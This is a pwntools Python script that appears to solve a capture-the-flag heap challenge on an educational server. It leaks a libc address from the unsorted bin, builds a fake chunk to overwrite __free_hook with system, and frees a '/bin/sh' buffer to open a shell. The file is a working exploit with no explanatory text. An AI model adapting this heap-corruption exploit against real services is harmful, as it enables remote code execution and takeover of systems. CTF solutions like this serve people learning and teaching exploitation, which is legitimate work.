from pwn import *
from struct import pack
import sys

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']

r = remote('edu-ctf.zoolab.org',10007)

def ABCstruct(r):
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ',"0")
    r.sendlineafter('> ','A'*8)
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ',"0")
    r.sendlineafter('> ',str(int(0x418)))
    r.sendline("A")
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ','B'*8) 
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ',str(int(0x18)))
    r.sendline("B")
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ','C'*8)



def leak(r):#leak from unsorted bin   leak to main_arena address
    r.sendlineafter('> ',"3")
    r.sendlineafter('> ',"0")
    r.sendlineafter('> ',"4")
    r.recvuntil('data: ')
    lib = u64(r.recv(6).ljust(8,b'\x00')) - 0x1ecbe0
    print("Hacks : ",hex(lib))
    freehook = lib + 0x1eee48
    sys = lib + 0x52290
    return freehook,sys


def fake_chunk(r,freehook,sys):#fake chunk overflow object "data"
    fake_chunk = flat(
        0,           0x21,
        b'CCCCCCCC', b'CCCCCCCC',
        freehook,
    )
    data = b'/bin/sh\x00'.ljust(0x10, b'B')
    
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ',str(int(0x38)))
    r.sendline(data + fake_chunk)
    
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ',str(int(0x80)))
    r.sendline(p64(sys))
    
def get_shell(r):
    r.sendlineafter('> ',"3")
    r.sendlineafter('> ',"1")

ABCstruct(r)
freehook,sys=leak(r)
fake_chunk(r,freehook,sys)
get_shell(r)
r.interactive()

